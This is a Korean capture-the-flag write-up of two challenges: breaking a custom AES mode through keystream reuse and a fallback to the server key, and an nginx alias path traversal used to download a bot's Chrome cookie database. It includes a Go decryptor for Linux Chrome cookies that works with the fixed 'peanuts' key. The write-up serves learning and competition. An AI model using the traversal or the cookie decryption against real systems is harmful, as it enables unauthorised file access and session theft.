# crypto/my better zed

### Challenge

```
.
├── Dockerfile
├── app.py
├── openzedlib
│   ├── __init__.py
│   ├── aes_cbc_zed.py
│   └── openzed.py
├── requirements.txt
└── web
    ├── static
    │   └── css
    │       └── main.css
    └── templates
        └── index.html
```

자체 파일 암호화 라이브러리인 OpenZED를 웹 서비스로 제공하는 문제다. 서버는 시작할 때 랜덤 16바이트 키를 한 번 만들어 두고 그것으로 플래그와 사용자 파일을 암호화한다.

app.py : 
```python
FLAG = os.getenv("FLAG", "PWNME{flag_test}")
KEY = os.urandom(16)
USER = b"pwnme"

assert len(FLAG) <= 16
```

엔드포인트는 세 개다. `/encrypt_flag` 는 서버 키로 암호화한 플래그 컨테이너를 주고, `/encrypt` 는 업로드한 파일을 암호화해 주고, `/decrypt` 는 컨테이너를 복호화해 준다.

암호화 로직에는 CBC와 CFB를 섞은 자체 모드가 사용된다.

openzedlib/aes_cbc_zed.py : 
```python
def encrypt(self, plaintext: bytes):
    iv = self.iv
    ciphertext = b""
    ecb_cipher = AES.new(key=self.key, mode=AES.MODE_ECB)

    for pos in range(0, len(plaintext), 16):
        chunk = plaintext[pos:pos+16]

        # AES CFB for the last block or if there is only one block
        if len(plaintext[pos+16:pos+32]) == 0 :
            #if plaintext length <= 16, iv = self.iv
            if len(plaintext) <= 16 :
                prev=iv                          # [1]
            # else, iv = previous ciphertext
            else:
                prev=ciphertext[pos-16:pos]

            prev = ecb_cipher.encrypt(prev)
            ciphertext += xor(chunk, prev)        # [2]
        ...
```

마지막 블록만 CFB로 처리한다. 그런데 `assert len(FLAG) <= 16` 길이 제한 때문에 플래그는 항상 한 블록이고, 한 블록이면 첫 블록이 곧 마지막 블록이므로 이 분기로만 들어간다.

[1]에서 `prev` 가 IV가 되고 [2]에서 그걸 AES-ECB로 암호화한 값과 평문을 XOR한다. 즉 플래그의 암호문은 다음과 같다.

$$
C = P \oplus E_k(IV)
$$

같은 키와 IV를 사용하면 평문과 관계없이 동일한 키스트림 $E_k(IV)$가 생성된다. 따라서 동일한 조건에서 알려진 평문을 한 번 암호화할 수 있다면 키스트림을 복원할 수 있다.

IV는 컨테이너 메타데이터에 hex 문자열로 저장된다. 

openzedlib/openzed.py: 
```python
metadata["iv"] = self.iv.hex()
```

그리고 `/encrypt/` 는 IV를 사용자 입력으로 받는다.

```python
def generate_iv(self, iv):
    if iv == None:
        self.iv = os.urandom(16)
        return
    ...
    iv = bytes.fromhex(iv)
    if len(iv) != 16:
        raise ValueError("IV should have a length of 16")
    self.iv = iv
```

남은 문제는 플래그 암호화에 사용된 서버 키로 임의의 평문을 암호화하는 것이다. `/encrypt/`의 credential 처리에는 다음과 같은 취약점이 있다.

app.py: 
```python
if request.form["username"] and request.form["password"]:
    username = request.form["username"].encode()
    password = bytes.fromhex(request.form["password"])
else:
    username = USER                               # [3]
    password = KEY
```

[3]에서 둘 중 하나라도 빈 문자열이면 서버가 사용자 입력 대신 서버의 `KEY` 로 암호화한다. 따라서 password를 빈 값으로 보내면 서버 키로 임의의 평문을 암호화시킬 수 있다.

언뜻 보면 `decrypt/`를 패딩 오라클로 이용할 수도 있어 보이지만, 이 구현은 패딩을 사용하지 않는다. `pad`를 import하기만 하고 실제로 호출하지 않으며, 마지막 블록을 CFB 방식으로 처리하므로 암호문 길이도 평문 길이와 같다.

### Solve

먼저 `/encrypt_flag/`에서 플래그 암호문과 IV를 얻는다. 이후 같은 IV를 지정하고 16바이트의 널 데이터를 서버 키로 암호화한다.

평문이 모두 0이므로 암호문은

$$
0^{16}\oplus E_k(IV)=E_k(IV)
$$

가 되어 키스트림 자체가 된다. 이를 플래그 암호문과 XOR하면 원래 플래그를 복원할 수 있다.

```python
import json, zlib, requests
from operator import xor

base_url = "https://mybetterzed-4a9fccbc36aabc8b.deploy.phreaks.fr"

# 컨테이너 구조: OZED(4) + 메타데이터 JSON + 널 패딩(합 300) + zlib(암호문)
r = requests.get(f"{base_url}/encrypt_flag/").content
iv = json.loads(r[4:304].rstrip(b"\x00"))["iv"]
flag_enc = zlib.decompress(r[304:])

# password 를 빈 값으로 보내면 서버가 자기 KEY 로 암호화한다
r = requests.post(
    f"{base_url}/encrypt/",
    files={'file': ('test.txt', b'\x00' * 16, 'application/octet-stream')},
    data={'username': 'pwnme', 'password': '', 'iv': iv}
)
keystream = zlib.decompress(r.content[304:])

print(bytes(map(xor, flag_enc, keystream)).decode())
```

---

# web/hack the bot 1

### Challenge

URL을 제출하면 puppeteer 봇이 그 페이지를 방문하고, 방문 기록을 로그 파일로 남기는 서비스다.

source/app.js: 
```javascript
const logPath = '/tmp/bot_folder/logs/';
const browserCachePath = '/tmp/bot_folder/browser_cache/';

const cookie = {
    name: 'Flag',
    value: "PWNME{FAKE_FLAG}",
    sameSite: 'Strict'
};
```

봇은 브라우저 프로필을 `browser_cache` 에 두고, 방문한 URL이 `http://localhost/` 로 시작할 때만 플래그 쿠키를 설정한다. 

```javascript
const browser = await puppeteer.launch({
    headless: 'new',
    args: ['--remote-allow-origins=*','--no-sandbox', '--disable-dev-shm-usage', `--user-data-dir=${browserCachePath}`]
});

const page = await browser.newPage();
await page.goto(url);

if (url.startsWith("http://localhost/")) {
    await page.setCookie(cookie);
}
```

쿠키는 `browser_cache` 아래 Chrome 프로필로 디스크에 저장된다.

로그는 nginx가 직접 서빙한다.

nginx.conf: 
```
location /logs {
    autoindex off;
    alias /tmp/bot_folder/logs/;
    try_files $uri $uri/ =404;
}
```

`location` 경로에는 끝 슬래시가 없지만 `alias` 경로에는 붙어 있다. nginx는 요청 경로에서 `/logs` 만 떼고 나머지를 alias에 그대로 이어 붙이므로, `/logs../` 는 `/tmp/bot_folder/logs/../` 즉 `/tmp/bot_folder/` 로 해석되어 로그 디렉토리 밖 상위 디렉터리에 접근할 수 있다.

다만 `autoindex off`설정 때문에 디렉토리 자체를 요청하면 목록 대신 403이 반환된다. 

```
GET /logs../browser_cache/ HTTP/2
Host: hackthebot2-c6010f7132947be6.deploy.phreaks.fr
...
```

```
HTTP/2 403 Forbidden
Server: nginx/1.22.1
...
```

디렉토리 목록은 볼 수 없지만, 정확한 파일 경로로 파일을 직접 지목하면 읽힌다.

### Solve

먼저 `/report` 에 `http://localhost/` 를 제출해 봇이 플래그 쿠키를 생성하게 만든다. 그 다음 alias traversal로 Chrome 프로필의 쿠키 DB를 내려받는다.

```
GET /logs../browser_cache/Default/Cookies
```

![](images/PWNME_CTF_Quals_2025_1.png)

DB를 SQLite로 열어 보면 `Flag` 쿠키가 있는데 값이 암호화되어 있고 `v10` 접두사가 붙어 있다. 같은 경로의 `Preferences` 파일에서 봇이 사용하는 Chrome 버전도 확인할 수 있다.

리눅스 Chrome은 키체인이 없으면 `peanuts` 라는 고정 비밀번호로 쿠키를 암호화한다. 여기에 salt `saltysalt`, PBKDF2-SHA1을 돌려 AES-128 키를 만들고, IV는 공백 16바이트를 쓴다. 전부 공개된 상수이므로 그대로 복호화하면 플래그가 나온다. 

```go
package main

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/sha1"
	"fmt"
	"log"
	"strings"

	"golang.org/x/crypto/pbkdf2"
)

func main() {
	encryptedBytes := []byte{118, 49, 48, 227, 190, 31, 40, 109, 122, 38, 24, 155, 166, 25, 201, 193, 35, 91, 221, 221, 89, 72, 250, 41, 36, 34, 228, 221, 245, 137, 57, 140, 109, 122, 167}

	// v10 접두사 제거
	dataToDecrypt := encryptedBytes
	if string(encryptedBytes[:3]) == "v10" {
		dataToDecrypt = encryptedBytes[3:]
	}

	// 리눅스 Chrome 고정 키
	key := pbkdf2.Key([]byte("peanuts"), []byte("saltysalt"), 1, 16, sha1.New)

	// IV 는 공백 16바이트
	iv := make([]byte, 16)
	for i := range iv {
		iv[i] = ' '
	}

	block, err := aes.NewCipher(key)
	if err != nil {
		log.Panic(err)
	}

	decrypted := make([]byte, len(dataToDecrypt))
	cipher.NewCBCDecrypter(block, iv).CryptBlocks(decrypted, dataToDecrypt)

	// PKCS#7 패딩 제거
	padLen := int(decrypted[len(decrypted)-1])
	if padLen > 0 && padLen <= 16 {
		decrypted = decrypted[:len(decrypted)-padLen]
	}

	fmt.Printf("쿠키: %s\n", strings.TrimRight(string(decrypted), "\x00"))
}
```

### Reference

- https://gist.github.com/microo8/d0ecb52ec592971a466a3189287631c7
